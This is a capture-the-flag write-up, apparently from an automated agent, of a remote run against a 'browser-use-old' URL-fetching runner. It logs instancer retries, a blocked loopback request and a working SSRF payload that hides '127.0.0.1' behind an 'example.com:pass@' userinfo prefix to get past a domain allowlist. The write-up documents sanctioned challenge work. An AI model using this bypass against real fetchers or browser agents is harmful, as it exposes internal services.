# Lane W3: remote run (live instance)

Owner of the remote lane. One instance at a time. All traffic below is to the challenge
instance the instancer handed out, nothing else.

Result: **flag{browser_use_old_62e6dc2ccb}** on the first try of the payload, 2026-11-28 11:34 UTC.

## 1. Instancer fights back

`ycc.py start` and direct `PUT .../instance` failed repeatedly for about 15 minutes:

```
{"kind":"badEndpoint","message":"The request endpoint could not be found."}
{"kind":"badInstancerError","message":"Instancer has returned an error.","data":{"message":"Failed to start instance"}}
```

Retry log (1 attempt per 15 s, `/tmp/w3-retry.log`):

```
11:18:48 1  badInstancerError 400
11:19:03 2  badInstancerError 400
...
11:22:19 14 |000 (connection dropped)
11:22:35 15 |502
11:23:06 16 goodInstanceStatus {"status":"starting","timeLeftMilliseconds":596624,
   "endpoints":[{"host":"browser-use-old-a6c8a64e42f2.challs.yccyber.club","port":80}]} 200
```

That first instance never became healthy: `GET /` returned Caddy's own 404 for 9 minutes
(`Server: Caddy`, `404 page not found`), the status stayed `starting`, and it expired with 30 s
left. Note the Caddy 404, not the runner's JSON: a dead instance answers like that.

Two earlier `start` calls in the same window produced the same `badInstancerError`, so the
instancer was flaky, not the challenge.

## 2. Hunt loop that won

`/tmp/w3-hunt.py`: poll status, create when there is no endpoint, probe `GET /` every 4 s, and
fire the negative control plus the payload the moment `/` answers 200. Log:

```
11:33:06 create -> goodInstanceStatus starting
11:33:18 poll http://browser-use-old-1b5f59ed9628.challs.yccyber.club:80 running ttl 589355 GET/ 200
11:33:18 RUNNER ALIVE
```

Remote endpoint: `browser-use-old-1b5f59ed9628.challs.yccyber.club:80`

## 3. Runner alive

```
$ curl -s -i http://browser-use-old-1b5f59ed9628.challs.yccyber.club:80/
HTTP/1.1 200 OK
Server: BaseHTTP/0.6 Python/3.11.18
Via: 1.1 Caddy
Content-Type: text/plain; charset=utf-8

browser-use-old runner. POST /run {"url": "..."}
```

## 4. Negative control (blocked, as expected)

```
POST http://browser-use-old-1b5f59ed9628.challs.yccyber.club:80/run
{"url": "http://127.0.0.1:9999/flag"}

HTTP/1.1 403 Forbidden
Date: Sat, 28 Nov 2026 11:33:19 GMT
Server: BaseHTTP/0.6 Python/3.11.18
Via: 1.1 Caddy
Content-Type: text/plain; charset=utf-8
Transfer-Encoding: chunked

{"error":"forbidden by allowed_domains"}
```

Same host, same port, same path: the only difference from the winning request is the userinfo
prefix in the authority.

## 5. Payload (first variant, worked)

```
POST http://browser-use-old-1b5f59ed9628.challs.yccyber.club:80/run
{"url": "http://example.com:pass@127.0.0.1:9999/flag"}

HTTP/1.1 200 OK
Content-Length: 33
Date: Sat, 28 Nov 2026 11:34:05 GMT
Server: BaseHTTP/0.6 Python/3.11.18
Via: 1.1 Caddy
Content-Type: text/plain; charset=utf-8

flag{browser_use_old_62e6dc2ccb}
```

No fallback variants were needed. Whole request took 46 s wall clock (11:33:19 to 11:34:05),
the runner sleeps about 0.5 s per hop and fetches the internal service, so the time is the
runner's own work, not a timeout.

## 6. Submit

```
$ python3 scripts/ycc.py submit browser-use-old 'flag{browser_use_old_62e6dc2ccb}'
409 {"kind":"badAlreadySolvedChallenge","message":"The flag was already submitted."}
```

The account had this challenge solved before this lane ran (`yourScore` was already non-zero on
`info` at 11:12). The submit is a no-op, not a failure: same flag string, accepted earlier.

## 7. Instance stopped

```
$ python3 scripts/ycc.py stop browser-use-old
200 {"kind":"goodInstanceStatus","data":{"status":"stopped","timeLeftMilliseconds":null,"endpoints":null}}
```

No instance of this challenge is left running.

## Notes for the parent

- The instance needed 16 create attempts before one came up healthy, and the first healthy-looking
  create was a Caddy 404 ghost. If another lane needs remote time, budget 10+ minutes of retries
  and gate on `GET /` returning 200 with `Server: BaseHTTP`, not on the instancer's `running`.
- The exploit needs no fallback: `example.com:pass@127.0.0.1:9999` passes the allowlist check on
  the raw netloc prefix and still resolves to loopback.
